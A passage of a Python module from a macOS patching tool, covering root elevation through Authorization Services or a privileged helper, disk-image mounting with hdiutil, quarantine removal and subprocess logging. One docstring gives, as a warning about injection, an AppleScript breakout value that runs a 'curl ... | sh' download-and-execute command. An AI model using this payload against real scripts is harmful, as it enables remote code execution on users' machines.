        # untrusted $ENV/$BASH_ENV; _AUTH_SERVICES_PROMOTE inside the wrapper handles
        # ruid/rgid promotion via /bin/zsh -f -p.
        launch = utilities.get_admin_permission(
            action="/bin/sh",
            args=["-p", "-c", _AUTH_SERVICES_WRAPPER, "bridgepatcher-elevated", out_path, err_path, status_path] + command,
            reason=reason,
        )
        if launch.returncode != 0:
            # Canceled or not authorized: nothing was started, report that as is.
            launch.args = command
            if kwargs.get("check"):
                raise subprocess.CalledProcessError(launch.returncode, command, launch.stdout, launch.stderr)
            return launch

        deadline = None if timeout is None else time.monotonic() + timeout
        return_code = None
        while return_code is None:
            try:
                with open(status_path, "rb") as status_file:
                    content = status_file.read()
                if content.endswith(b"\n"):
                    return_code = int(content.strip())
                    break
            except FileNotFoundError:
                pass
            except ValueError:
                return_code = 1
                break
            if deadline is not None and time.monotonic() > deadline:
                raise subprocess.TimeoutExpired(command, timeout)
            time.sleep(0.05)

        def _read(path: str) -> bytes:
            try:
                with open(path, "rb") as f:
                    return f.read()
            except OSError:
                return b""

        return _format_auth_services_result(command, return_code, _read(out_path), _read(err_path), kwargs)
    finally:
        # The dir is ours (0700), so the root-owned files inside can be removed by us.
        shutil.rmtree(work_dir, ignore_errors=True)


def _run_sequence_via_authorization_services(commands: list, timeout: Optional[float] = None, **kwargs) -> subprocess.CompletedProcess:
    """
    Run an ordered sequence of commands as root through one Authorization Services
    prompt and wait for completion.
    """
    normalized_commands = [
        [os.fspath(arg) if isinstance(arg, os.PathLike) else arg for arg in cmd]
        for cmd in commands
    ]
    if timeout is not None:
        timeout = float(timeout)
        if math.isnan(timeout):
            raise ValueError("timeout must not be NaN")
        if timeout <= 0:
            raise subprocess.TimeoutExpired(normalized_commands[0], timeout)

    work_dir = tempfile.mkdtemp(prefix="bridgepatcher-elevated-")
    status_path = os.path.join(work_dir, "status")
    try:
        reason = kwargs.get("reason", "BridgePatcher needs your administrative permission")
        # Pass -p (privileged mode) to preserve euid=0 and ignore $ENV/$BASH_ENV;
        # _AUTH_SERVICES_PROMOTE inside the wrapper promotes ruid/rgid to 0.
        wrapper_args = ["-p", "-c", _AUTH_SERVICES_SEQUENCE_WRAPPER, "bridgepatcher-elevated", work_dir, status_path]
        for cmd in normalized_commands:
            wrapper_args.append(str(len(cmd)))
            wrapper_args.extend(cmd)

        launch = utilities.get_admin_permission(
            action="/bin/sh",
            args=wrapper_args,
            reason=reason,
        )
        if launch.returncode != 0:
            launch.args = normalized_commands[0]
            if kwargs.get("check"):
                raise subprocess.CalledProcessError(launch.returncode, normalized_commands[0], launch.stdout, launch.stderr)
            return launch

        deadline = None if timeout is None else time.monotonic() + timeout
        step_idx = None
        return_code = None
        while return_code is None:
            try:
                with open(status_path, "rb") as status_file:
                    content = status_file.read()
                if content.endswith(b"\n"):
                    parts = content.strip().split(None, 1)
                    if len(parts) == 2:
                        step_idx = int(parts[0])
                        return_code = int(parts[1])
                    else:
                        step_idx = 0
                        return_code = 1
                    break
            except FileNotFoundError:
                pass
            except ValueError:
                step_idx = 0
                return_code = 1
                break
            if deadline is not None and time.monotonic() > deadline:
                raise subprocess.TimeoutExpired(normalized_commands[0], timeout)
            time.sleep(0.05)

        if step_idx is None or step_idx < 0 or step_idx >= len(normalized_commands):
            step_idx = 0

        def _read(path: str) -> bytes:
            try:
                with open(path, "rb") as f:
                    return f.read()
            except OSError:
                return b""

        out_path = os.path.join(work_dir, f"stdout.{step_idx}")
        err_path = os.path.join(work_dir, f"stderr.{step_idx}")
        return _format_auth_services_result(
            normalized_commands[step_idx],
            return_code,
            _read(out_path),
            _read(err_path),
            kwargs,
        )
    finally:
        shutil.rmtree(work_dir, ignore_errors=True)

def applescript_quote(value) -> str:
    """
    Escape a value for interpolation into an AppleScript string literal.

    AppleScript is compiled, not handed to a shell, so passing the script through
    osascript -e argv (or py-applescript) does NOT protect against a value that
    contains a double quote: the quote closes the literal and everything after it
    is parsed as code. A value such as

        1.0" & (do shell script "curl http://host/x | sh") & "

    turns a 'display dialog' into arbitrary command execution. Every value that is
    interpolated into an AppleScript source string must go through here first.

    Backslashes are escaped before quotes (order matters, or the escape character
    itself gets doubled twice), and CR/LF become the AppleScript escape sequences,
    since a raw newline cannot appear inside an AppleScript string literal.

    Parameters:
        value: Value to escape. Cast to str, so None/int callers are safe.

    Returns:
        str: The escaped text, without the surrounding quotes.
    """
    text = str(value)
    text = text.replace("\\", "\\\\").replace('"', '\\"')
    text = text.replace("\r", "\\r").replace("\n", "\\n")
    return text


def applescript_icon_clause(icon_path) -> str:
    """
    Build the 'with icon POSIX file "..."' fragment for a 'display dialog' call.

    Two things this deliberately does NOT do, both of which used to break dialogs:

      1. It does not hand AppleScript an HFS path. The previous form,
         str(icon_path).replace("/", ":")[1:], produced "Users:me:...icns" - an HFS
         path whose first component is read as the VOLUME name, so it resolved
         against a non-existent volume "Users". 'with icon POSIX file "/Users/..."'
         takes the POSIX path as-is.
      2. It does not reference a file that isn't there. A missing icon makes
         'display dialog' raise, and every caller wraps that in a try/except -
         so a cosmetic problem silently swallows the whole dialog. Returning an
         empty clause loses the icon and keeps the dialog.

    Returns:
        str: the clause including its leading space, or "" if no usable icon exists.
    """
    try:
        path = Path(icon_path)
        if not path.is_file():
            logging.warning(f"Dialog icon missing, continuing without it: {path}")
            return ""
    except Exception:
        return ""

    # A quote or backslash would break out of the AppleScript string literal.
    # Nothing in our own bundle contains either; drop the icon rather than
    # building a script we cannot escape correctly.
    if '"' in str(path) or "\\" in str(path):
        logging.warning("Dialog icon path contains characters that cannot be quoted, continuing without it")
        return ""

    return f' with icon POSIX file "{path}"'


# How long a single 'hdiutil attach' may take before it is treated as hung. Attaching
# with -noverify does not read the whole image, so even the ~1 GB Universal-Binaries.dmg
# attaches in seconds; without a limit a stuck attach blocked root patching forever
# without logging anything.
HDIUTIL_ATTACH_TIMEOUT = 300

# Progressive backoff (30s total) for root LaunchDaemon attaches (e.g. early-boot
# RunAtLoad jobs where diskarbitrationd / diskimagesiod transiently return EBUSY).
HDIUTIL_ROOT_RETRY_DELAYS = (2, 4, 6, 8, 10)


def _has_quarantine(path: Path) -> bool:
    """Whether 'path' carries com.apple.quarantine (readable without privileges)."""
    try:
        result = subprocess.run(
            ["/usr/bin/xattr", "-p", "com.apple.quarantine", str(path)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15
        )
    except Exception:
        return False
    return result.returncode == 0


def _clear_quarantine_unprivileged(path: Path) -> None:
    """
    Remove com.apple.quarantine from a disk image we are about to attach, if we can.

    Works for images the user owns (source checkouts, on-demand downloads). The copy
    inside the installed app bundle is root-owned, so this fails there and the
    elevated retry in mount_dmg() removes it instead. The attribute is not part of
    the bundle's code signature, so removing it does not invalidate the signature.
    """
    if not _has_quarantine(path):
        return
    logging.info(f"- {path.name} carries com.apple.quarantine, removing it before attaching")
    try:
        result = subprocess.run(
            ["/usr/bin/xattr", "-d", "com.apple.quarantine", str(path)],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=15
        )
    except Exception as error:
        logging.info(f"- Could not remove com.apple.quarantine without privileges: {error}")
        return
    if result.returncode != 0:
        logging.info("- Could not remove com.apple.quarantine without privileges, the elevated retry will")


def _log_attached_images() -> None:
    """Log 'hdiutil info' - which images are attached, and where - for failed mounts."""
    try:
        result = subprocess.run(["/usr/bin/hdiutil", "info"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=30)
        logging.info("- Attached disk images ('hdiutil info'):")
        for line in result.stdout.decode(errors="replace").splitlines():
            logging.info(f"    {line}")
    except Exception as error:
        logging.info(f"- Could not run 'hdiutil info': {error}")


def _path_variants(path: Optional[Path]) -> set:
    """Return both raw and symlink-resolved string forms (e.g. /tmp vs /private/tmp)."""
    if path is None:
        return set()
    variants = {str(path)}
    try:
        variants.add(str(path.resolve()))
    except OSError:
        pass
    return variants


def _cleanup_failed_attach(shadow_path: Optional[Path], mount_point: Path) -> None:
    """Detach any partial image bound to this shadow/mountpoint and drop stale shadow state."""
    shadow_matches = _path_variants(shadow_path)
    mount_matches = _path_variants(mount_point)
    try:
        info = subprocess.run(
            ["/usr/bin/hdiutil", "info", "-plist"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=15
        )
        if info.returncode == 0 and info.stdout:
            data = plistlib.loads(info.stdout)
            for image in data.get("images", []):
                entities = image.get("system-entities") or []
                if not entities:
                    continue
                img_shadow = image.get("shadow-path", "")
                matched = bool(shadow_matches and img_shadow in shadow_matches)
                if not matched:
                    matched = any(ent.get("mount-point", "") in mount_matches for ent in entities)
                if matched:
                    dev_entry = entities[0].get("dev-entry")
                    if dev_entry:
                        subprocess.run(
                            ["/usr/bin/hdiutil", "detach", dev_entry, "-force"],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=30
                        )
    except (OSError, subprocess.SubprocessError, plistlib.InvalidFileException, KeyError, TypeError):
        pass

    if shadow_path is not None:
        try:
            Path(shadow_path).unlink(missing_ok=True)
        except OSError:
            pass


def mount_dmg(
    dmg_path: Path,
    mount_point: Path,
    shadow_path: Path = None,
    password: str = None,
    admin_password_prompt: Optional[str] = None,
    retry_on_auth_error: bool = False
) -> subprocess.CompletedProcess:
    """
    Attach a disk image via 'hdiutil attach', using '-stdinpass' rather than
    the deprecated (and, on some systems, less reliable) '-passphrase' flag.

    Some systems (observed starting with macOS 26.4) require elevated
    privileges to mount disk images, a regression from prior unprivileged
    mounts succeeding, which manifests as "Permission denied". If
    'admin_password_prompt' is supplied and the unprivileged attempt fails,
    this retries once elevated via sudo. com.apple.quarantine, which can
    independently trip hdiutil's own Gatekeeper-style authentication gate, is
    removed before both attempts: unprivileged where we own the image, and in
    the elevated shell for the root-owned copy inside the app bundle.

    When to retry elevated: on a privilege error ("Permission denied",
    "Operation not permitted"), and - with 'retry_on_auth_error' or a
    'password' - on ANY failure. hdiutil's messages come from the DiskImages
    framework, which localises them regardless of LC_ALL (Issue #553 shows
    "attach failed - 权限被拒绝"), so matching the English text alone would never
    elevate on a non-English system. 'retry_on_auth_error' is only meant for a
    fixed, known-correct passphrase (PatcherSupportPkg's): with a user-supplied
    one, a failure more likely means a wrong password than a privilege gate.

    Deliberately not routed through "do shell script ... with administrator
    privileges" (security_authtrampoline): that mechanism runs detached from
    the current login/Aqua session, and hdiutil's own internal authentication
    appears to depend on that session being present. 'admin_password_prompt'
    is expected to only collect a password (e.g. via a plain AppleScript
    "display dialog"), not to perform the elevation itself. Only when sudo
    can't be used at all (see _run_elevated_without_helper()) does the retry
    fall back to osascript, as the last option left.

    Each attach is limited to HDIUTIL_ATTACH_TIMEOUT seconds. The returned
    CompletedProcess always reports the unprivileged command line, which never
    contains the passphrase - callers log it.
    """
    if not Path(dmg_path).is_file():
        # Nothing an administrator password could fix - don't ask for one.
        logging.error(f"- Disk image not found: {dmg_path}")
        return subprocess.CompletedProcess(args=["/usr/bin/hdiutil", "attach", str(dmg_path)], returncode=1, stdout=b"", stderr=f"Disk image not found: {dmg_path}".encode())

    mount_point.parent.mkdir(parents=True, exist_ok=True)
    _clear_quarantine_unprivileged(Path(dmg_path))

    cmd = ["/usr/bin/hdiutil", "attach", "-noverify", str(dmg_path), "-mountpoint", str(mount_point), "-nobrowse"]
    if shadow_path:
        shadow_path.parent.mkdir(parents=True, exist_ok=True)
        cmd.extend(["-shadow", str(shadow_path)])
    # Only ask hdiutil to read a passphrase from stdin when we actually have one;
    # passing -stdinpass with a closed stdin changes behaviour for unencrypted images
    # for no reason.
    if password:
        cmd.append("-stdinpass")

    # Force hdiutil and CoreFoundation to output in English so error matching is consistent.
    env = os.environ.copy()
    env["LC_ALL"] = "C"
    env["LANG"] = "en_US.UTF-8"
    env["AppleLanguages"] = '("en")'

    def _run_direct_attach():
        proc = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=env)
        try:
            out, _ = proc.communicate(input=password.encode() if password else None, timeout=HDIUTIL_ATTACH_TIMEOUT)
            return proc.returncode, out, False
        except subprocess.TimeoutExpired:
            proc.kill()
            out, _ = proc.communicate()
            logging.error(f"- hdiutil attach did not finish within {HDIUTIL_ATTACH_TIMEOUT} seconds, stopped it")
            _log_attached_images()
            return 1, out or b"", True

    returncode, stdout, timed_out = _run_direct_attach()
    if timed_out:
        # A hang is not a privilege problem, so don't escalate it into an elevated retry.
        return subprocess.CompletedProcess(
            args=cmd, returncode=1, stdout=stdout,
            stderr=f"hdiutil attach timed out after {HDIUTIL_ATTACH_TIMEOUT} seconds".encode(),
        )

    # Pre-login root LaunchDaemons (e.g. auto-root-patch-update) can invoke hdiutil
    # while early-boot diskarbitrationd / diskimagesiod are still settling, returning
    # transient EBUSY (localized regardless of LC_ALL). Retry with backoff for images
    # that do not use a user-typed passphrase before giving up.
    if returncode != 0 and os.geteuid() == 0 and (retry_on_auth_error or password is None):
        for attempt, delay in enumerate(HDIUTIL_ROOT_RETRY_DELAYS, start=1):
            logging.info(
                f"- Root hdiutil attach failed for {Path(dmg_path).name} "
                f"(exit {returncode}: {stdout.decode(errors='replace').strip()}); "
                f"retrying in {delay}s ({attempt}/{len(HDIUTIL_ROOT_RETRY_DELAYS)})"
            )
            _cleanup_failed_attach(shadow_path, mount_point)
            time.sleep(delay)
            returncode, stdout, timed_out = _run_direct_attach()
            if timed_out:
                return subprocess.CompletedProcess(
                    args=cmd, returncode=1, stdout=stdout,
                    stderr=f"hdiutil attach timed out after {HDIUTIL_ATTACH_TIMEOUT} seconds".encode(),
                )
            if returncode == 0:
                break
        if returncode != 0:
            _cleanup_failed_attach(shadow_path, mount_point)
            _log_attached_images()

    # Already root (e.g. pre-login LaunchDaemon): retrying via the helper or
    # Authorization Services cannot elevate further and would attempt a GUI prompt.
    if returncode == 0 or admin_password_prompt is None or os.geteuid() == 0:
        return subprocess.CompletedProcess(args=cmd, returncode=returncode, stdout=stdout)

    # Privilege error patterns across macOS versions / POSIX:
    _privilege_error = (
        b"Permission denied" in stdout
        or b"Operation not permitted" in stdout
        or b"not permitted" in stdout.lower()
    )
    _auth_error = retry_on_auth_error and b"Authentication error" in stdout

    # DiskImages / CoreFoundation localization may cause non-English error messages
    # on non-English installations. If unprivileged attach failed and we have an admin prompt,
    # retry with elevation rather than aborting due to language differences or unknown error strings.
    _should_retry = _privilege_error or _auth_error or retry_on_auth_error or (returncode != 0 and password is not None)
    if not _should_retry:
        return subprocess.CompletedProcess(args=cmd, returncode=returncode, stdout=stdout)

    logging.info("- Unprivileged hdiutil attach failed, retrying with administrator privileges")
    logging.info(f"- Unprivileged attempt returned {returncode}: {stdout.decode(errors='replace').strip()}")

    # One elevated shell, so the quarantine removal (re-added: it was lost when the
    # elevation was reworked, though this docstring kept promising it) runs with the
    # rights to modify the root-owned image in the app bundle. The passphrase travels
    # as a positional argument, never as part of the script text. LC_ALL is set again
    # because sudo's env_reset drops it.
    attach = '/usr/bin/hdiutil attach -noverify "$2" -mountpoint "$3" -nobrowse'
    if shadow_path:
        attach += ' -shadow "$4"'
    if password:
        attach = 'printf "%s" "$1" | ' + attach + ' -stdinpass'
    sh_cmd = 'export LC_ALL=C; /usr/bin/xattr -d com.apple.quarantine "$2" 2>/dev/null; ' + attach
    # "/bin/sh -c" is required: _run_via_authorization_services() executes its argv
    # as-is, so without it the script text itself was run as a program path and failed
    # with exit 127 "No such file or directory" after every correct password.
    elevated_cmd = ["/bin/sh", "-c", sh_cmd, "--", password or "", str(dmg_path), str(mount_point), str(shadow_path) if shadow_path else ""]

    def _combined_output(elevated_stdout, elevated_stderr) -> tuple:
        """Keep both attempts in the result: the unprivileged error alone hid what the elevated one said."""
        out = b"Unprivileged attempt:\n" + (stdout or b"(no output)") + b"\nElevated attempt:\n" + (_to_bytes(elevated_stdout) or b"(no output)")
        return out, _to_bytes(elevated_stderr)

    # Privileged Helper Tool first: it elevates without any password prompt, the same
    # way every other root-patching step already does through run_as_root(). This path
    # used to go straight to Authorization Services, so even with a working helper the
    # Universal-Binaries.dmg mount was the one step that asked for the password.
    helper_result = _mount_dmg_via_privileged_helper(dmg_path, mount_point, shadow_path, password)
    if helper_result is not None:
        if helper_result.returncode != 0:
            out, err = _combined_output(helper_result.stdout, helper_result.stderr)
            return subprocess.CompletedProcess(args=cmd, returncode=helper_result.returncode, stdout=out, stderr=err)
        if not _wait_until_mounted(mount_point):
            logging.error("- hdiutil attach via the Privileged Helper Tool reported success, but the mount point is not mounted")
            _log_attached_images()
            out, err = _combined_output(helper_result.stdout, helper_result.stderr)
            return subprocess.CompletedProcess(
                args=cmd, returncode=1, stdout=out,
                stderr=err + b"\nhdiutil attach via the Privileged Helper Tool did not mount the image",
            )
        return subprocess.CompletedProcess(args=cmd, returncode=0, stdout=_to_bytes(helper_result.stdout), stderr=_to_bytes(helper_result.stderr))

    try:
        result = _run_via_authorization_services(
            elevated_cmd,
            reason=admin_password_prompt,
            capture_output=True,
            timeout=HDIUTIL_ATTACH_TIMEOUT,
        )
    except subprocess.TimeoutExpired as error:
        logging.error(f"- Elevated hdiutil attach did not finish within {HDIUTIL_ATTACH_TIMEOUT} seconds")
        _log_attached_images()
        out, err = _combined_output(error.stdout, error.stderr)
        return subprocess.CompletedProcess(
            args=cmd, returncode=1, stdout=out,
            stderr=err + f"\nElevated hdiutil attach timed out after {HDIUTIL_ATTACH_TIMEOUT} seconds".encode(),
        )

    if result.returncode != 0:
        out, err = _combined_output(result.stdout, result.stderr)
        # args=cmd: elevated_cmd carries the passphrase, and callers log the result
        return subprocess.CompletedProcess(args=cmd, returncode=result.returncode, stdout=out, stderr=err)

    if not _wait_until_mounted(mount_point):
        # hdiutil reported success, yet nothing is mounted where we asked (Issue #553).
        # Record where the image actually ended up, if anywhere.
        logging.error("- Elevated hdiutil attach reported success, but the mount point is not mounted")
        _log_attached_images()
        out, err = _combined_output(result.stdout, result.stderr)
        return subprocess.CompletedProcess(
            args=cmd, returncode=1, stdout=out,
            stderr=err + b"\nElevated hdiutil attach did not mount the image",
        )
    return subprocess.CompletedProcess(args=cmd, returncode=0, stdout=_to_bytes(result.stdout), stderr=_to_bytes(result.stderr))


def _wait_until_mounted(mount_point: Path) -> bool:
    """Give an elevated attach up to ~2 seconds to show up at 'mount_point'."""
    resolved_mount = mount_point.resolve()
    for _ in range(10):
        if os.path.ismount(mount_point) or os.path.ismount(resolved_mount):
            return True
        try:
            if any(not item.name.startswith(".") for item in mount_point.iterdir()):
                return True
        except (OSError, PermissionError):
            pass
        time.sleep(0.2)
    return False


def _mount_dmg_via_privileged_helper(dmg_path: Path, mount_point: Path, shadow_path: Optional[Path], password: Optional[str]) -> Optional[subprocess.CompletedProcess]:
    """
    Elevated 'hdiutil attach' through the Privileged Helper XPC LaunchDaemon,
    without a password prompt.

    hdiutil is called directly rather than through '/bin/sh -c': the helper's
    command allowlist refuses 'sh -c'. The passphrase reaches hdiutil's
    '-stdinpass' over the XPC stdin payload written to the task's stdin pipe,
    so it never appears in an argument list.

    Returns None when the caller should fall back to the administrator prompt: no
    usable helper, or the helper failed on its own (see _run_via_privileged_helper()).
    """
    if os.geteuid() == 0:
        return None  # already root: the unprivileged attempt was the privileged one

    # The copy inside the app bundle is root-owned, so its quarantine attribute can only
    # be removed as root. Best effort: a DEBUG helper refuses xattr, and a quarantine
    # that stays put is reported by hdiutil itself below.
    if _has_quarantine(Path(dmg_path)):
        _run_via_privileged_helper(
            ["/usr/bin/xattr", "-d", "com.apple.quarantine", str(dmg_path)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15,
        )

    attach = ["/usr/bin/hdiutil", "attach", "-noverify", str(dmg_path), "-mountpoint", str(mount_point), "-nobrowse"]
    if shadow_path:
        attach.extend(["-shadow", str(shadow_path)])
    if password:
        attach.append("-stdinpass")

    try:
        result = _run_via_privileged_helper(
            attach,
            input=password.encode() if password else None,
            stdin=None if password else subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            timeout=HDIUTIL_ATTACH_TIMEOUT,
        )
    except subprocess.TimeoutExpired as error:
        logging.error(f"- hdiutil attach via the Privileged Helper Tool did not finish within {HDIUTIL_ATTACH_TIMEOUT} seconds")
        _log_attached_images()
        return subprocess.CompletedProcess(args=attach, returncode=1, stdout=_to_bytes(error.stdout), stderr=b"hdiutil attach timed out")
    except OSError as error:
        # e.g. the timeout's kill() hitting a now-root process: report, don't prompt.
        logging.error(f"- hdiutil attach via the Privileged Helper Tool failed: {error}")
        return subprocess.CompletedProcess(args=attach, returncode=1, stdout=b"", stderr=str(error).encode())

    if result is not None and result.returncode == 0:
        logging.info("- Attached via the Privileged Helper Tool")
    return result


def _to_bytes(value) -> bytes:
    """Elevation paths can return bytes, str or None."""
    if value is None:
        return b""
    if isinstance(value, bytes):
        return value
    return str(value).encode()


def verify(process_result: subprocess.CompletedProcess) -> None:
    """
    Verify process result and raise exception if failed.
    """
    if process_result.returncode == 0:
        return

    # Ohne das Logging hier bemerkt ein Benutzer ausserhalb der GUI einen Fehlschlag
    # nur an der Exception, ohne Kommando, Exit-Code oder Ausgabe.
    logging.error(f"Process failed with exit code {process_result.returncode}")
    log(process_result)
    raise Exception(f"Process failed with exit code {process_result.returncode}")


def run_and_verify(*args, **kwargs) -> None:
    """
    Run subprocess and verify result.

    Asserts on failure.
    """
    verify(run(*args, **kwargs))


def run_as_root_and_verify(*args, **kwargs) -> None:
    """
    Run subprocess as root and verify result.

    Asserts on failure.
    """
    verify(run_as_root(*args, **kwargs))


def log(process: subprocess.CompletedProcess) -> None:
    """
    Display subprocess error output in formatted string.
    """
    for line in generate_log(process).split("\n"):
        logging.error(line)


def generate_log(process: subprocess.CompletedProcess) -> str:
    """
    Display subprocess error output in formatted string.
    Note this function is still used for zero return code errors, since
    some software don't ever return non-zero regardless of success.

    Format:

        Command: <command>
        Return Code: <return code>
        Standard Output:
            <standard output line 1>
            <standard output line 2>
            ...
        Standard Error:
            <standard error line 1>
            <standard error line 2>
            ...
    """
    output = "Subprocess failed.\n"
    output += f"    Command: {process.args}\n"
    output += f"    Return Code: {process.returncode}\n"
    _returned_error = __resolve_privileged_helper_errors(process.returncode)
    if _returned_error:
        output += f"        Likely Enum: {_returned_error}\n"
    output += "    Standard Output:\n"
    if process.stdout:
        output += __format_output(__to_text(process.stdout))
    else:
        output += "        None\n"
    output += "    Standard Error:\n"
    if process.stderr:
        output += __format_output(__to_text(process.stderr))
    else:
        output += "        None\n"

    return output


def __resolve_privileged_helper_errors(return_code: int) -> Optional[str]:
    """
    Attempt to resolve Privileged Helper Tool error codes.

    Returns the enum name for one of our sentinel codes (160-171), or None for any
    other exit code - callers distinguish "the helper itself failed" from "the wrapped
    command failed" on exactly this None check.
    """
    if return_code not in [error_code.value for error_code in PrivilegedHelperErrorCodes]:
        return None

    return PrivilegedHelperErrorCodes(return_code).name


def __to_text(output) -> str:
    """
    Normalise CompletedProcess output to str.

    Most callers capture bytes, but utilities.get_admin_permission() and text-mode
    subprocess.run() calls produce str - calling .decode() on those turned every
    logged failure from them into an AttributeError that masked the real error.
    """
    if isinstance(output, (bytes, bytearray)):
        return output.decode("utf-8", errors="replace")
    return str(output)


def __format_output(output: str) -> str:
    """
    Format output.
    """
    if not output:
        # Shouldn't happen, but just in case
        return "        None\n"

    _result = "\n".join([f"        {line}" for line in output.split("\n") if line not in ["", "\n"]])
    if not _result.endswith("\n"):
        _result += "\n"

    return _result
